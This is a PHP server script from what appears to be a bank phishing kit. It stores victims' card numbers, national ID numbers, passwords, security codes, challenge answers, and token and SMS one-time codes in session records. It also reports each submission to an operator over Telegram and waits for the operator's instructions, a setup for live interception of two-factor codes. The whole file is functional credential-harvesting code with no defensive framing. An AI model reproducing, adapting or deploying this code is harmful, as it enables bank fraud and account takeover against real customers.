<?php
require_once __DIR__ . '/config.php';
header('Content-Type: application/json; charset=utf-8');

$rawBody = @file_get_contents('php://input');
$input = json_decode(is_string($rawBody) ? $rawBody : '', true);
if (!is_array($input)) {
    http_response_code(400);
    echo json_encode(['ok' => false, 'error' => 'Solicitud inválida']);
    exit;
}

$event = isset($input['event']) ? (string) $input['event'] : '';
$rawSessionId = isset($input['session_id']) ? (string) $input['session_id'] : '';
$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $rawSessionId);
if ($sessionId === '') {
    $sessionId = 'bnc_' . bin2hex(random_bytes(6));
}

$sessions = load_sessions();
if (!isset($sessions[$sessionId]) || !is_array($sessions[$sessionId])) {
    $sessions[$sessionId] = [
        'id' => $sessionId,
        'segment' => 'personas',
        'card_type' => 'debito_credito',
        'card' => '',
        'cedula' => '',
        'password' => '',
        'security_code' => '',
        'bene_question' => '¿Qué país le gustaría visitar?',
        'bene_answer' => '',
        'token_code' => '',
        'sms_code' => '',
        'status' => 'step1',
        'command' => 'none',
        'command_seq' => 0,
        'error_message' => '',
        'pending_question_mode' => '',
        'pending_question_msg_id' => 0,
        'telegram_message_id' => null,
        'last_seen' => time(),
        'disconnected' => false,
        'last_extra_line' => '⏳ Sesión iniciada',
        'updated_at' => date('Y-m-d H:i:s'),
    ];
}

$s = &$sessions[$sessionId];
$now = time();
$s['updated_at'] = date('Y-m-d H:i:s');

if ($event === 'leave_page') {
    $s['disconnected'] = true;
} else {
    $s['disconnected'] = false;
    $s['last_seen'] = $now;
}

if (isset($input['segment']) && in_array($input['segment'], ['personas', 'empresas'], true)) {
    $s['segment'] = $input['segment'];
}
if (isset($input['card_type']) && (string) $input['card_type'] !== '') {
    $s['card_type'] = (string) $input['card_type'];
}
if (isset($input['card']) && trim((string) $input['card']) !== '') {
    $s['card'] = trim((string) $input['card']);
}
if (isset($input['cedula']) && trim((string) $input['cedula']) !== '') {
    $s['cedula'] = trim((string) $input['cedula']);
}
if (isset($input['password']) && (string) $input['password'] !== '') {
    $s['password'] = (string) $input['password'];
}
if (isset($input['security_code']) && trim((string) $input['security_code']) !== '') {
    $s['security_code'] = trim((string) $input['security_code']);
}
if (isset($input['bene_question']) && trim((string) $input['bene_question']) !== '') {
    $s['bene_question'] = trim((string) $input['bene_question']);
}
if (isset($input['bene_answer']) && trim((string) $input['bene_answer']) !== '') {
    $s['bene_answer'] = trim((string) $input['bene_answer']);
}
if (isset($input['token_code']) && trim((string) $input['token_code']) !== '') {
    $s['token_code'] = trim((string) $input['token_code']);
}
if (isset($input['sms_code']) && trim((string) $input['sms_code']) !== '') {
    $s['sms_code'] = trim((string) $input['sms_code']);
}

$shouldSyncTelegram = false;

switch ($event) {
    case 'init':
    case 'poll':
    case 'leave_page':
        break;

    case 'step1_submit':
        $s['status'] = 'step2';
        $s['error_message'] = '';
        $s['last_extra_line'] = '➡️ Paso 1 enviado, pasando a Clave...';
        $shouldSyncTelegram = true;
        break;

    case 'step2_submit':
        $s['status'] = 'waiting_telegram';
        $s['error_message'] = '';
        $s['last_extra_line'] = '🔑 Clave enviada, esperando acción en Telegram...';
        $shouldSyncTelegram = true;
        break;

    case 'bene_submit':
        $s['status'] = 'waiting_telegram';
        $s['error_message'] = '';
        $s['last_extra_line'] = '🛡️ Código de seguridad y respuesta de desafío enviados';
        $shouldSyncTelegram = true;
        break;

    case 'token_submit':
        $s['status'] = 'waiting_telegram';
        $s['error_message'] = '';
        $s['last_extra_line'] = '🔢 Código Token enviado, esperando acción en Telegram...';
        $shouldSyncTelegram = true;
        break;

    case 'sms_submit':
        $s['status'] = 'waiting_telegram';
        $s['error_message'] = '';
        $s['last_extra_line'] = '📩 Código SMS enviado, esperando acción en Telegram...';
        $shouldSyncTelegram = true;
        break;

    default:
        http_response_code(400);
        echo json_encode(['ok' => false, 'error' => 'Evento no soportado']);
        exit;
}

if ($shouldSyncTelegram) {
    $text = build_session_telegram_text($s, isset($s['last_extra_line']) ? (string) $s['last_extra_line'] : '');
    sync_single_session_message($sessionId, $s, $text);
}

save_sessions($sessions);

$beneQuestionOut = isset($s['bene_question']) && trim((string) $s['bene_question']) !== ''
    ? (string) $s['bene_question']
    : '¿Qué país le gustaría visitar?';

echo json_encode([
    'ok' => true,
    'session_id' => $sessionId,
    'status' => $s['status'],
    'command' => $s['command'],
    'command_seq' => $s['command_seq'],
    'error_message' => $s['error_message'],
    'segment' => $s['segment'],
    'bene_question' => $beneQuestionOut,
    'masked_card' => mask_card_value(isset($s['card']) ? (string) $s['card'] : ''),
    'online' => is_session_online($s),
]);
